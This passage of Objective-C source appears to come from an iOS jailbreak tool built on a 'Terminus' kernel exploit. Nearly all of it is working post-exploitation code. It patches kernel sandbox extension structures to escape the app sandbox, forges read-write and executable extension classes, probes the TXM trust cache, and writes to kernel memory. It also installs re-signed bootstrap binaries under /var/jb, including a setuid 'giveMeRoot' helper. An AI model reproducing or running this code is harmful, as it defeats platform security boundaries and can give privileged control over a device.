    if (kreadbuf(data, original, sizeof(original)) != 0) return NO;
    uint8_t root[2] = {'/', 0};
    if (!DOTerminusKWriteChecked(data, root, sizeof(root))) return NO;
    if (!DOTerminusKWrite64Checked(ext + 0x48, 1)) {
        DOTerminusKWriteChecked(data, original, sizeof(original));
        return NO;
    }
    if (DOTerminusVerifySandboxEscape(tag)) {
        DOTerminusLog(@"sbx[%s]: ext=%#llx data=%#llx oldLen=%llu handle=%llu",
            tag, ext, data, dataLen, kread64(ext + 0x08));
        return YES;
    }
    DOTerminusKWriteChecked(data, original, sizeof(original));
    DOTerminusKWrite64Checked(ext + 0x48, dataLen);
    return NO;
}

static BOOL DOTerminusTryBucket0Extensions(uint64_t extSet, uint64_t wantedHandle, BOOL matchAny, const char *tag)
{
    uint64_t hdr = kread_ptr(extSet);
    for (int hguard = 0; DOTerminusKernelPtr(hdr) && hguard < 16; hguard++) {
        uint64_t classPtr = kread_ptr(hdr + 0x10);
        char cls[65] = {0};
        BOOL haveClass = DOTerminusReadString(classPtr, cls, sizeof(cls));
        DOTerminusLog(@"sbx[%s]: bucket0 hdr=%#llx class=%s ft=%d",
            tag, hdr, haveClass ? cls : "(unreadable)", DOTerminusFrameType(hdr));
        if (haveClass && strncmp(cls, "com.apple.app-sandbox.read-write", 32) == 0) {
            uint64_t ext = kread_ptr(hdr + 0x08);
            for (int eguard = 0; DOTerminusKernelPtr(ext) && eguard < 64; eguard++) {
                uint64_t handle = kread64(ext + 0x08);
                uint64_t data = kread_ptr(ext + 0x40);
                uint64_t dataLen = kread64(ext + 0x48);
                BOOL handleMatch = matchAny || handle == wantedHandle ||
                    (uint32_t)handle == (uint32_t)wantedHandle;
                if (handleMatch) {
                    DOTerminusLog(@"sbx[%s]: candidate ext=%#llx handle=%llu data=%#llx len=%llu",
                        tag, ext, handle, data, dataLen);
                    if (DOTerminusPatchExtensionPathToRoot(ext, tag)) return YES;
                }
                uint64_t next = kread_ptr(ext);
                if (!DOTerminusKernelPtr(next) || next == ext) break;
                ext = next;
            }
        }
        uint64_t nextHdr = kread_ptr(hdr);
        if (!DOTerminusKernelPtr(nextHdr) || nextHdr == hdr) break;
        hdr = nextHdr;
    }
    return NO;
}

static int64_t DOTerminusSeedBucket0Extension(void)
{
    typedef char *(*sbx_issue_fn)(const char *, const char *, uint32_t);
    typedef int64_t (*sbx_consume_fn)(const char *);
    sbx_issue_fn issue = (sbx_issue_fn)dlsym(RTLD_DEFAULT, "sandbox_extension_issue_file_to_self");
    if (!issue) issue = (sbx_issue_fn)dlsym(RTLD_DEFAULT, "sandbox_extension_issue_file");
    sbx_consume_fn consume = (sbx_consume_fn)dlsym(RTLD_DEFAULT, "sandbox_extension_consume");
    if (!issue || !consume) {
        DOTerminusLog(@"sbx[seed]: issue=%p consume=%p unavailable", issue, consume);
        return -1;
    }
    NSArray<NSString *> *docs = NSSearchPathForDirectoriesInDomains(NSDocumentDirectory, NSUserDomainMask, YES);
    NSString *probeDir = docs.count ? [docs.firstObject stringByAppendingPathComponent:@"sbx_probe"] : nil;
    if (!probeDir.length) return -1;
    [[NSFileManager defaultManager] createDirectoryAtPath:probeDir withIntermediateDirectories:YES attributes:nil error:nil];
    errno = 0;
    char *token = issue("com.apple.app-sandbox.read-write", probeDir.fileSystemRepresentation, 0);
    if (!token) {
        DOTerminusLog(@"sbx[seed]: issue failed errno=%d (%s)", errno, strerror(errno));
        return -1;
    }
    errno = 0;
    int64_t handle = consume(token);
    int consumeErrno = errno;
    free(token);
    if (handle < 0) {
        DOTerminusLog(@"sbx[seed]: consume failed handle=%lld errno=%d (%s)",
            (long long)handle, consumeErrno, strerror(consumeErrno));
        return -1;
    }
    DOTerminusLog(@"sbx[seed]: consumed handle=%lld path=%s", (long long)handle, probeDir.fileSystemRepresentation);
    return handle;
}

static BOOL DOTerminusSBXOptionB(uint64_t extSet)
{
    if (!DOTerminusKernelPtr(extSet)) return NO;
    uint64_t prev = 0;
    uint64_t hdr = kread_ptr(extSet + 4 * 8);
    int guard = 0;
    while (DOTerminusKernelPtr(hdr) && guard++ < 64) {
        uint64_t ext = kread_ptr(hdr + 0x08);
        if (DOTerminusKernelPtr(ext)) {
            uint64_t data = kread_ptr(ext + 0x40);
            uint64_t dataLen = kread64(ext + 0x48);
            if (DOTerminusKernelPtr(data) && dataLen >= 0x41) break;
        }
        prev = hdr;
        hdr = kread_ptr(hdr);
    }
    if (!DOTerminusKernelPtr(hdr)) {
        DOTerminusLog(@"sbx[B]: no suitable bucket4 class node");
        return NO;
    }
    uint64_t ext = kread_ptr(hdr + 0x08);
    uint64_t data = kread_ptr(ext + 0x40);
    uint64_t dataLen = kread64(ext + 0x48);
    uint64_t oldClass = kread_ptr(hdr + 0x10);
    if (!DOTerminusKernelPtr(ext) || !DOTerminusKernelPtr(data) ||
        dataLen < 0x41 || !DOTerminusKernelPtr(oldClass)) {
        DOTerminusLog(@"sbx[B]: invalid candidate hdr=%#llx ext=%#llx data=%#llx len=%llu class=%#llx",
            hdr, ext, data, dataLen, oldClass);
        return NO;
    }
    char oldClassStr[65] = {0};
    if (!DOTerminusReadString(oldClass, oldClassStr, sizeof(oldClassStr)) ||
        strncmp(oldClassStr, "com.apple.app-sandbox.read", 26) != 0) {
        DOTerminusLog(@"sbx[B]: unexpected old class '%s' at %#llx", oldClassStr, oldClass);
        return NO;
    }
    DOTerminusLog(@"sbx[B]: candidate hdr=%#llx ext=%#llx data=%#llx len=%llu oldClass=%#llx ft(h/e/d/c)=%d/%d/%d/%d",
        hdr, ext, data, dataLen, oldClass,
        DOTerminusFrameType(hdr), DOTerminusFrameType(ext),
        DOTerminusFrameType(data), DOTerminusFrameType(oldClass));

    uint64_t unlinkAddr = prev ? prev : (extSet + 4 * 8);
    uint64_t next = kread_ptr(hdr);
    uint64_t newHead = kread_ptr(extSet);
    if (!DOTerminusWriteRangeAllowed(unlinkAddr, 8) ||
        !DOTerminusWriteRangeAllowed(hdr, 8) ||
        !DOTerminusWriteRangeAllowed(hdr + 0x10, 8) ||
        !DOTerminusWriteRangeAllowed(extSet, 8) ||
        !DOTerminusWriteRangeAllowed(data + 0x20, 33) ||
        !DOTerminusWriteRangeAllowed(data, 2) ||
        !DOTerminusWriteRangeAllowed(ext + 0x48, 8)) {
        DOTerminusLog(@"sbx[B]: preflight write safety failed");
        return NO;
    }

    static const char kReadWriteClass[] = "com.apple.app-sandbox.read-write";
    uint8_t cls33[33];
    memcpy(cls33, kReadWriteClass, 32);
    cls33[32] = 0;
    if (!DOTerminusKWriteChecked(data + 0x20, cls33, sizeof(cls33))) {
        DOTerminusLog(@"sbx[B]: class string write failed");
        return NO;
    }
    uint8_t verify[33] = {0};
    if (kreadbuf(data + 0x20, verify, sizeof(verify)) != 0 ||
        memcmp(verify, cls33, sizeof(cls33)) != 0) {
        DOTerminusLog(@"sbx[B]: class string verify failed");
        return NO;
    }
    if (!DOTerminusKWrite64Checked(hdr + 0x10, data + 0x20) ||
        kread_ptr(hdr + 0x10) != data + 0x20) {
        DOTerminusKWrite64Checked(hdr + 0x10, oldClass);
        DOTerminusLog(@"sbx[B]: class pointer update failed");
        return NO;
    }
    if (!DOTerminusKWrite64Checked(unlinkAddr, next) ||
        !DOTerminusKWrite64Checked(hdr, newHead) ||
        !DOTerminusKWrite64Checked(extSet, hdr)) {
        DOTerminusLog(@"sbx[B]: list relink failed (unlink=%#llx next=%#llx newHead=%#llx)",
            unlinkAddr, next, newHead);
        return NO;
    }
    uint8_t root[2] = {'/', 0};
    if (!DOTerminusKWriteChecked(data, root, sizeof(root)) ||
        !DOTerminusKWrite64Checked(ext + 0x48, 1)) {
        DOTerminusLog(@"sbx[B]: extension path patch failed");
        return NO;
    }
    DOTerminusLog(@"sbx[B]: relinked hdr=%#llx ext=%#llx data=%#llx oldClass=%#llx",
        hdr, ext, data, oldClass);
    if (DOTerminusVerifySandboxEscape("B")) return YES;
    DOTerminusLog(@"sbx[B]: verification failed");
    return NO;
}

static void DOTerminusDumpExtensionBuckets(uint64_t extSet)
{
    for (int bucket = 0; bucket < 9; bucket++) {
        uint64_t hdr = kread_ptr(extSet + bucket * 8);
        if (!DOTerminusKernelPtr(hdr)) continue;
        DOTerminusLog(@"sbx: bucket[%d] head=%#llx ft=%d", bucket, hdr, DOTerminusFrameType(hdr));
        for (int h = 0; DOTerminusKernelPtr(hdr) && h < 4; h++) {
            uint64_t classPtr = kread_ptr(hdr + 0x10);
            char cls[65] = {0};
            DOTerminusReadString(classPtr, cls, sizeof(cls));
            uint64_t ext = kread_ptr(hdr + 0x08);
            uint64_t data = DOTerminusKernelPtr(ext) ? kread_ptr(ext + 0x40) : 0;
            uint64_t dataLen = DOTerminusKernelPtr(ext) ? kread64(ext + 0x48) : 0;
            char dataPath[65] = {0};
            if (DOTerminusKernelPtr(data) && dataLen > 1 && dataLen < 4096) {
                DOTerminusReadString(data, dataPath, sizeof(dataPath));
            }
            DOTerminusLog(@"sbx: bucket[%d] hdr=%#llx class=%s ext=%#llx data=%#llx len=%llu path=%s",
                bucket, hdr, cls[0] ? cls : "(none)", ext, data, dataLen,
                dataPath[0] ? dataPath : "(none)");
            uint64_t next = kread_ptr(hdr);
            if (!DOTerminusKernelPtr(next) || next == hdr) break;
            hdr = next;
        }
    }
}

static uint64_t DOTerminusGetExtSet(uint64_t *sandboxOut)
{
    uint64_t proc = proc_self();
    if (!proc) return 0;
    uint64_t procRo = kread_ptr(proc + koffsetof(proc, proc_ro));
    uint64_t ucred = DOTerminusKernelPtr(procRo) ? kread_ptr(procRo + koffsetof(proc_ro, ucred)) : 0;
    uint64_t label = DOTerminusKernelPtr(ucred) ? kread_ptr(ucred + koffsetof(ucred, label)) : 0;
    uint64_t sandbox = 0;
    if (DOTerminusKernelPtr(label)) {
        uint64_t slotAddr = 0xfffffff0083c3fe4ULL + gSystemInfo.kernelConstant.slide;
        uint32_t slot = kread32(slotAddr);
        if (slot < 8) {
            sandbox = kread_ptr(label + 8 + (uint64_t)slot * 8);
        }
        if (!DOTerminusKernelPtr(sandbox)) sandbox = kread_ptr(label + 0x10);
    }
    if (sandboxOut) *sandboxOut = sandbox;
    return DOTerminusKernelPtr(sandbox) ? kread_ptr(sandbox + 0x10) : 0;
}

static BOOL DOTerminusProcessExecAllowed(const char *path)
{
    if (!path || !path[0]) return NO;
    if (DOTerminusSandboxCheck("process-exec*", SANDBOX_FILTER_PATH, path) == 0) return YES;
    return DOTerminusSandboxCheck("process-exec", SANDBOX_FILTER_PATH, path) == 0;
}

static BOOL DOTerminusIssueExecutableExtension(const char *appPath)
{
    typedef char *(*sbx_issue_fn)(const char *, const char *, uint32_t);
    typedef int64_t (*sbx_consume_fn)(const char *);
    sbx_issue_fn issue = (sbx_issue_fn)dlsym(RTLD_DEFAULT, "sandbox_extension_issue_file_to_self");
    if (!issue) issue = (sbx_issue_fn)dlsym(RTLD_DEFAULT, "sandbox_extension_issue_file");
    sbx_consume_fn consume = (sbx_consume_fn)dlsym(RTLD_DEFAULT, "sandbox_extension_consume");
    if (!issue || !consume) {
        DOTerminusLog(@"sbx[exec]: issue/consume unavailable");
        return NO;
    }
    const char *paths[] = { "/", appPath };
    for (size_t i = 0; i < sizeof(paths) / sizeof(paths[0]); i++) {
        if (!paths[i] || !paths[i][0]) continue;
        errno = 0;
        char *token = issue("com.apple.sandbox.executable", paths[i], 0);
        int issueErrno = errno;
        if (!token) {
            DOTerminusLog(@"sbx[exec]: issue path=%s failed errno=%d (%s)",
                paths[i], issueErrno, strerror(issueErrno));
            continue;
        }
        errno = 0;
        int64_t handle = consume(token);
        int consumeErrno = errno;
        free(token);
        DOTerminusLog(@"sbx[exec]: issue path=%s handle=%lld errno=%d (%s)",
            paths[i], (long long)handle, consumeErrno, strerror(consumeErrno));
        if (handle >= 0 && DOTerminusProcessExecAllowed(appPath)) {
            DOTerminusLog(@"sbx[exec]: granted by issued extension path=%s handle=%lld",
                paths[i], (long long)handle);
            return YES;
        }
    }
    return NO;
}

static BOOL DOTerminusTryExecutableExtension(uint64_t extSet, const char *appPath)
{
    if (!DOTerminusKernelPtr(extSet) || !appPath) return NO;
    uint64_t hdr = kread_ptr(extSet + 4 * 8);
    for (int hguard = 0; DOTerminusKernelPtr(hdr) && hguard < 16; hguard++) {
        uint64_t classPtr = kread_ptr(hdr + 0x10);
        char cls[65] = {0};
        DOTerminusReadString(classPtr, cls, sizeof(cls));
        if (strcmp(cls, "com.apple.sandbox.executable") == 0) {
            uint64_t ext = kread_ptr(hdr + 0x08);
            for (int eguard = 0; DOTerminusKernelPtr(ext) && eguard < 64; eguard++) {
                uint64_t data = kread_ptr(ext + 0x40);
                uint64_t dataLen = kread64(ext + 0x48);
                if (DOTerminusKernelPtr(data) && dataLen >= 2 && dataLen < 4096) {
                    char originalPath[65] = {0};
                    DOTerminusReadString(data, originalPath, sizeof(originalPath));
                    uint8_t original[2] = {0};
                    if (kreadbuf(data, original, sizeof(original)) == 0 &&
                        DOTerminusWriteRangeAllowed(data, 2) &&
                        DOTerminusWriteRangeAllowed(ext + 0x48, 8)) {
                        uint8_t root[2] = {'/', 0};
                        if (DOTerminusKWriteChecked(data, root, sizeof(root)) &&
                            DOTerminusKWrite64Checked(ext + 0x48, 1)) {
                            BOOL allowed = DOTerminusProcessExecAllowed(appPath);
                            DOTerminusLog(@"sbx[exec]: exec ext=%#llx path='%s' -> '/' exec=%d",
                                ext, originalPath, allowed);
                            if (allowed) return YES;
                            DOTerminusKWriteChecked(data, original, sizeof(original));
                            DOTerminusKWrite64Checked(ext + 0x48, dataLen);
                        }
                    }
                }
                uint64_t next = kread_ptr(ext);
                if (!DOTerminusKernelPtr(next) || next == ext) break;
                ext = next;
            }
        }
        uint64_t nextHdr = kread_ptr(hdr);
        if (!DOTerminusKernelPtr(nextHdr) || nextHdr == hdr) break;
        hdr = nextHdr;
    }
    return NO;
}

static BOOL DOTerminusExecEscape(const char *appPath)
{
    if (!appPath || !appPath[0]) return NO;
    if (DOTerminusProcessExecAllowed(appPath)) {
        DOTerminusLog(@"sbx[exec]: already allowed");
        return YES;
    }
    if (DOTerminusIssueExecutableExtension(appPath)) return YES;
    uint64_t extSet = DOTerminusGetExtSet(NULL);
    if (!DOTerminusKernelPtr(extSet)) {
        DOTerminusLog(@"sbx[exec]: extSet invalid");
        return NO;
    }
    if (DOTerminusTryExecutableExtension(extSet, appPath)) return YES;
    DOTerminusLog(@"sbx[exec]: executable extension probe failed");
    return NO;
}

static int DOTerminusSandboxEscape(void)
{
    uint64_t proc = proc_self();
    if (!proc) {
        DOTerminusLog(@"sbx: proc_self failed");
        return -1;
    }
    uint64_t procRo = kread_ptr(proc + koffsetof(proc, proc_ro));
    uint64_t ucred = DOTerminusKernelPtr(procRo) ? kread_ptr(procRo + koffsetof(proc_ro, ucred)) : 0;
    uint64_t label = DOTerminusKernelPtr(ucred) ? kread_ptr(ucred + koffsetof(ucred, label)) : 0;
    uint32_t slot = 0;
    uint64_t sandbox = 0;
    if (DOTerminusKernelPtr(label)) {
        uint64_t slotAddr = 0xfffffff0083c3fe4ULL + gSystemInfo.kernelConstant.slide;
        slot = kread32(slotAddr);
        if (slot < 8) {
            sandbox = kread_ptr(label + 8 + (uint64_t)slot * 8);
        }
        if (!DOTerminusKernelPtr(sandbox)) sandbox = kread_ptr(label + 0x10);
    }
    uint64_t extSet = DOTerminusKernelPtr(sandbox) ? kread_ptr(sandbox + 0x10) : 0;
    DOTerminusLog(@"sbx: proc=%#llx procRo=%#llx ucred=%#llx label=%#llx slot=%u sandbox=%#llx extSet=%#llx",
        proc, procRo, ucred, label, slot, sandbox, extSet);
    DOTerminusLog(@"sbx: ft(proc/ro/ucred/label/sandbox/extSet)=%d/%d/%d/%d/%d/%d",
        DOTerminusFrameType(proc), DOTerminusFrameType(procRo), DOTerminusFrameType(ucred),
        DOTerminusFrameType(label), DOTerminusFrameType(sandbox), DOTerminusFrameType(extSet));
    if (!DOTerminusKernelPtr(extSet)) {
        DOTerminusLog(@"sbx: extSet invalid");
        return -1;
    }

    DOTerminusDumpExtensionBuckets(extSet);

    if (DOTerminusTryBucket0Extensions(extSet, 0, YES, "existing")) {
        DOTerminusLog(@"sbx: escaped via existing bucket0 extension");
        return 0;
    }

    int64_t handle = DOTerminusSeedBucket0Extension();
    if (handle >= 0) {
        uint64_t newSet = kread_ptr(sandbox + 0x10);
        if (!DOTerminusKernelPtr(newSet)) newSet = extSet;
        DOTerminusLog(@"sbx[seed]: new extSet=%#llx", newSet);
        if (DOTerminusTryBucket0Extensions(newSet, (uint64_t)handle, NO, "seeded") ||
            DOTerminusTryBucket0Extensions(newSet, (uint64_t)handle, YES, "seeded-any")) {
            DOTerminusLog(@"sbx: escaped via seeded extension");
            return 0;
        }
        extSet = newSet;
    }

    if (DOTerminusSBXOptionB(extSet)) {
        DOTerminusLog(@"sbx: escaped via option B");
        return 0;
    }
    DOTerminusLog(@"sbx: escape failed");
    return -1;
}

static void DOTerminusProbeTrustCache(void)
{
    DOTerminusLog(@"trustcache: offsets next=%u prev=%u type=%u size=%u file=%u struct=%u",
        koffsetof(trustcache, nextptr), koffsetof(trustcache, prevptr),
        koffsetof(trustcache, type), koffsetof(trustcache, size),
        koffsetof(trustcache, fileptr), ksizeof(trustcache));
    uint64_t tcRoot = ksymbol_txm(txm_trustcache_root);
    DOTerminusLog(@"trustcache: txm_trustcache_root=%#llx", tcRoot);
    if (tcRoot) {
        uint64_t target = kread_ptr(tcRoot + 0x20);
        uint64_t head = DOTerminusKernelPtr(target) ? kread_ptr(target) : 0;
        DOTerminusLog(@"trustcache: target=%#llx head=%#llx", target, head);
        uint64_t node = head;
        uint64_t tail = 0;
        int count = 0;
        while (DOTerminusKernelPtr(node) && count < 64) {
            uint64_t next = koffsetof(trustcache, nextptr)
                ? kread_ptr(node + koffsetof(trustcache, nextptr)) : 0;
            uint64_t file = koffsetof(trustcache, fileptr)
                ? kread_ptr(node + koffsetof(trustcache, fileptr)) : 0;
            uint64_t type = koffsetof(trustcache, type)
                ? kread64(node + koffsetof(trustcache, type)) : 0;
            uint64_t size = koffsetof(trustcache, size)
                ? kread64(node + koffsetof(trustcache, size)) : 0;
            if (count < 8 || !next) {
                DOTerminusLog(@"trustcache[%d]: node=%#llx type=%llu size=%llu file=%#llx next=%#llx ft=%d",
                    count, node, type, size, file, next, DOTerminusFrameType(node));
            }
            tail = node;
            count++;
            if (!DOTerminusKernelPtr(next) || next == node) break;
            node = next;
        }
        DOTerminusLog(@"trustcache: count=%d tail=%#llx", count, tail);
        if (DOTerminusKernelPtr(tail) && koffsetof(trustcache, nextptr)) {
            uint64_t tailNextAddr = tail + koffsetof(trustcache, nextptr);
            DOTerminusLog(@"trustcache: tail nextptr=%#llx ft=%d safe=%d",
                tailNextAddr, DOTerminusFrameType(tailNextAddr),
                gJBTerminusWriteIsSafe ? gJBTerminusWriteIsSafe(tailNextAddr) : -1);
        }
    }

    DOTerminusLog(@"trustcache: kalloc_global=%d kalloc_local=%d kfree_global=%d",
        gPrimitives.kalloc_global != NULL, gPrimitives.kalloc_local != NULL,
        gPrimitives.kfree_global != NULL);
    if (gPrimitives.kalloc_global) {
        uint64_t mem = 0;
        int kr = kalloc(&mem, 0x4000);
        if (kr == 0 && DOTerminusKernelPtr(mem)) {
            uint64_t magic = 0x1122334455667788ULL;
            int ft = DOTerminusFrameType(mem);
            int mode = DOTerminusWriteMode(mem, 8);
            int wr = DOTerminusKWrite64Checked(mem, magic) ? 0 : -1;
            uint64_t back = DOTerminusKernelPtr(mem) ? kread64(mem) : 0;
            DOTerminusLog(@"trustcache: kalloc mem=%#llx ft=%d mode=%d wr=%d back=%#llx match=%d",
                mem, ft, mode, wr, back, back == magic);
        }
        else {
            DOTerminusLog(@"trustcache: kalloc failed kr=%d", kr);
        }
    }
}


// Copies the ESign-signed bootstrap/basebin copies out of the app bundle over
// the ad-hoc originals in /var/jb. The framework packs were signed by ESign
// with the developer certificate at install time; the manifest records the
// destination path inside /var/jb for each pack.
static void DOTerminusApplySignedBinaries(void)
{
    NSString *bundle = [NSBundle mainBundle].bundlePath;
    NSString *manifestPath = [bundle stringByAppendingPathComponent:@"Frameworks/PB_manifest.txt"];
    NSString *manifest = [NSString stringWithContentsOfFile:manifestPath encoding:NSUTF8StringEncoding error:nil];
    if (!manifest.length) {
        DOTerminusLog(@"signed-binaries: manifest missing");
        return;
    }
    NSFileManager *fm = [NSFileManager defaultManager];
    // Write into the actual jailbreak root (JBROOT_PATH) when it is known, so
    // the files land in the same tree Dopamine treats as its root even if the
    // /var/jb symlink has not been created yet; /var/jb is the fallback.
    NSString *varJbRoot = JBROOT_PATH(@"/");
    if (!varJbRoot.length) varJbRoot = @"/var/jb";

    // Sileo.app resources (the deb payload) copied in-process; the two
    // Mach-Os in it come from the signed manifest below.
    NSString *sileoData = [bundle stringByAppendingPathComponent:@"Frameworks/SileoData/Sileo.app"];
    if ([fm fileExistsAtPath:sileoData]) {
        NSDirectoryEnumerator *en = [fm enumeratorAtPath:sileoData];
        int sileoFiles = 0;
        for (NSString *rel in en) {
            BOOL isDir = NO;
            NSString *srcPath = [sileoData stringByAppendingPathComponent:rel];
            [fm fileExistsAtPath:srcPath isDirectory:&isDir];
            NSString *dstPath = [[varJbRoot stringByAppendingPathComponent:@"Applications/Sileo.app"]
                stringByAppendingPathComponent:rel];
            NSDictionary *attrs = [fm attributesOfItemAtPath:srcPath error:nil];
            if (isDir || attrs[NSFileType] == NSFileTypeDirectory) {
                [fm createDirectoryAtPath:dstPath withIntermediateDirectories:YES attributes:nil error:nil];
            }
            else {
                [fm createDirectoryAtPath:[dstPath stringByDeletingLastPathComponent]
                    withIntermediateDirectories:YES attributes:nil error:nil];
                [fm removeItemAtPath:dstPath error:nil];
                if ([fm copyItemAtPath:srcPath toPath:dstPath error:nil]) sileoFiles++;
            }
        }
        DOTerminusLog([NSString stringWithFormat:@"signed-binaries: sileo tree files=%d", sileoFiles]);
    }

    int applied = 0, failed = 0;
    for (NSString *line in [manifest componentsSeparatedByString:@"\n"]) {
        if (!line.length) continue;
        NSArray *parts = [line componentsSeparatedByString:@"\t"];
        if (parts.count < 2) continue;
        NSString *idx = parts[0];
        NSString *rel = parts[1];
        NSString *src = [bundle stringByAppendingPathComponent:
            [NSString stringWithFormat:@"Frameworks/%@.framework/%@", idx, idx]];
        NSString *dst = [varJbRoot stringByAppendingPathComponent:rel];
        if (![fm fileExistsAtPath:src]) { failed++; continue; }
        [fm removeItemAtPath:dst error:nil];
        [fm createDirectoryAtPath:[dst stringByDeletingLastPathComponent]
            withIntermediateDirectories:YES attributes:nil error:nil];
        NSError *copyError = nil;
        if ([fm copyItemAtPath:src toPath:dst error:&copyError]) {
            mode_t mode = [rel hasSuffix:@"/giveMeRoot"] ? 04755 : 0755;
            [fm setAttributes:@{NSFilePosixPermissions:@(mode)} ofItemAtPath:dst error:nil];
            applied++;
        }
        else {
            failed++;
            if (failed <= 5) {
                DOTerminusLog([NSString stringWithFormat:@"signed-binaries: copy %@ failed: %@",
                    rel, copyError.localizedDescription ?: @"?"]);
            }
        }
    }
    DOTerminusLog([NSString stringWithFormat:@"signed-binaries: applied=%d failed=%d", applied, failed]);
}

// AMFI developer-branch probe. ESign re-signs every binary inside the app
// bundle with the user's Apple Development certificate. JBTool.framework is
// shipped in the IPA precisely so ESign gives it that signature; executing it
// tells us whether AMFI accepts a developer-signed helper (CoreTrust policy
// 0x80 + development profile + Developer Mode) even though ad-hoc Procursus
// binaries are refused. Every candidate is spawned and its result logged.
static void DOTerminusRunAmfiProbe(void)
{
    NSString *bundlePath = [NSBundle mainBundle].bundlePath;
    NSString *docsPath = DOTerminusDocsPath();
    NSString *outPath = [docsPath stringByAppendingPathComponent:@"jbtool.out"];
    NSFileManager *fm = [NSFileManager defaultManager];
    [fm removeItemAtPath:outPath error:nil];

    NSString *bundleTool = [bundlePath stringByAppendingPathComponent:@"Frameworks/JBTool.framework/JBTool"];
    NSString *flatTool = [bundlePath stringByAppendingPathComponent:@"Frameworks/jbtool"];
    NSData *toolData = [NSData dataWithContentsOfFile:bundleTool];
    if (!toolData) toolData = [NSData dataWithContentsOfFile:flatTool];

    DOTerminusLog([NSString stringWithFormat:
        @"amfi-probe: tool data=%lu bundleExists=%d flatExists=%d",
        (unsigned long)toolData.length, [fm fileExistsAtPath:bundleTool], [fm fileExistsAtPath:flatTool]]);

    NSMutableArray *candidates = [NSMutableArray array];
    if (bundleTool) [candidates addObject:bundleTool];
    if (flatTool) [candidates addObject:flatTool];
    if (toolData.length) {
        [fm createDirectoryAtPath:@"/var/jb" withIntermediateDirectories:YES attributes:nil error:nil];
        NSString *copied = @"/var/jb/jbtool";
        if ([toolData writeToFile:copied atomically:YES]) {
            [fm setAttributes:@{NSFilePosixPermissions:@0755} ofItemAtPath:copied error:nil];
            [candidates addObject:copied];
        }
    }
    [candidates addObject:@"/var/jb/basebin/jbctl"];
    [candidates addObject:@"/var/jb/usr/bin/apt-get"];

    extern char **environ;
    for (NSString *path in candidates) {
        if (![fm fileExistsAtPath:path]) {
            DOTerminusLog([NSString stringWithFormat:@"amfi-probe: missing %@", path]);
            continue;
        }
        [fm removeItemAtPath:outPath error:nil];
        posix_spawnattr_t attr;
        posix_spawnattr_init(&attr);
        char *argv[] = { (char *)path.fileSystemRepresentation, (char *)outPath.fileSystemRepresentation, NULL };
        pid_t pid = 0;
        errno = 0;
        int r = posix_spawn(&pid, path.fileSystemRepresentation, NULL, &attr, argv, environ);
        int e = errno;
        posix_spawnattr_destroy(&attr);
        int status = -1;
        if (r == 0) {
            for (int i = 0; i < 3000; i++) {
                if (waitpid(pid, &status, WNOHANG) == pid) break;
                usleep(1000);
            }
        }
        NSString *out = [NSString stringWithContentsOfFile:outPath encoding:NSUTF8StringEncoding error:nil];
        DOTerminusLog([NSString stringWithFormat:
            @"amfi-probe: spawn %@ -> r=%d errno=%d status=%#x out=%@",
            path, r, e, status, out.length ? [out stringByTrimmingCharactersInSet:[NSCharacterSet newlineCharacterSet]] : @"(none)"]);
    }
    DOTerminusLog(@"amfi-probe: done");
}

#define kCFPreferencesNoContainer CFSTR("kCFPreferencesNoContainer")
void _CFPreferencesSetValueWithContainer(CFStringRef key, CFPropertyListRef value, CFStringRef applicationID, CFStringRef userName, CFStringRef hostName, CFStringRef containerPath);
Boolean _CFPreferencesSynchronizeWithContainer(CFStringRef applicationID, CFStringRef userName, CFStringRef hostName, CFStringRef containerPath);
CFArrayRef _CFPreferencesCopyKeyListWithContainer(CFStringRef applicationID, CFStringRef userName, CFStringRef hostName, CFStringRef containerPath);
CFDictionaryRef _CFPreferencesCopyMultipleWithContainer(CFArrayRef keysToFetch, CFStringRef applicationID, CFStringRef userName, CFStringRef hostName, CFStringRef containerPath);

//char *_dirhelper(int a, char *dst, size_t size);

NSString *const JBErrorDomain = @"JBErrorDomain";
typedef NS_ENUM(NSInteger, JBErrorCode) {
    JBErrorCodeFailedToFindKernel            = -1,
    JBErrorCodeFailedKernelPatchfinding      = -2,
    JBErrorCodeFailedLoadingExploit          = -3,
    JBErrorCodeFailedExploitation            = -4,
    JBErrorCodeFailedBuildingPhysRW          = -5,
    JBErrorCodeFailedCleanup                 = -6,
    JBErrorCodeFailedGetRoot                 = -7,
    JBErrorCodeFailedUnsandbox               = -8,
    JBErrorCodeFailedPlatformize             = -9,
    JBErrorCodeFailedBasebinTrustcache       = -10,
    JBErrorCodeFailedLaunchdInjection        = -11,
    JBErrorCodeFailedInitProtection          = -12,
    JBErrorCodeFailedInitFakeLib             = -13,
    JBErrorCodeFailedDuplicateApps           = -14,
};

@implementation DOJailbreaker

- (BOOL)usingTerminusExploit
{
    DOExploit *kernelExploit = [DOExploitManager sharedManager].selectedKernelExploit;
    return [kernelExploit.identifier hasPrefix:@"com.parth.terminus"];
}

// True inside the SETEXEC root child: the app was re-executed by the Terminus
// transition (TERMINUS_ROOT_EXEC=1, euid 0). This process keeps the app's
// sandbox label (SPTM makes the label/cred RO), so plain fork/exec is refused
// and only in-process work plus in-place SETEXEC are available.
- (BOOL)terminusRootChild
{
    const char *rootExec = getenv("TERMINUS_ROOT_EXEC");
    return [self usingTerminusExploit] && rootExec && rootExec[0] &&
        strcmp(rootExec, "0") != 0 && geteuid() == 0;
}

- (NSError *)gatherSystemInformation
{
    NSString *kernelPath = [[DOEnvironmentManager sharedManager] accessibleKernelPath];
    if (!kernelPath) return [NSError errorWithDomain:JBErrorDomain code:JBErrorCodeFailedToFindKernel userInfo:@{NSLocalizedDescriptionKey:@"Failed to find kernelcache. Ensure your device is properly connected to the internet. If it still does not work, try installing Dopamine via TrollStore instead."}];
    NSLog(@"Kernel at %@", kernelPath);

    NSString *sptmPath = [[DOEnvironmentManager sharedManager] accessibleSPTMPath];
    if (sptmPath) {
        NSLog(@"SPTM at %@", sptmPath);
    }
    NSString *txmPath = [[DOEnvironmentManager sharedManager] accessibleTXMPath];
    if (txmPath) {
        NSLog(@"TXM at %@", txmPath);
    }
    
    [[DOUIManager sharedInstance] sendLog:DOLocalizedString(@"Patchfinding") debug:NO];
    
    int r = xpf_start_with_kernel_path(kernelPath.fileSystemRepresentation, sptmPath ? sptmPath.fileSystemRepresentation : NULL, txmPath ? txmPath.fileSystemRepresentation : NULL);
    if (r == 0) {
        char *sets[] = {
            "translation",
            "trustcache",
            "sandbox",
            "physmap",
            "struct",
            "physrw",
            "IOSurface",
            NULL,
            NULL,
            NULL,
            NULL,
            NULL,
        };

        uint32_t idx = 0;
        while(sets[++idx]);

        if (xpf_set_is_supported("devmode")) {
            sets[idx++] = "devmode"; 
        }
        if (xpf_set_is_supported("badRecovery")) {
            sets[idx++] = "badRecovery"; 
        }
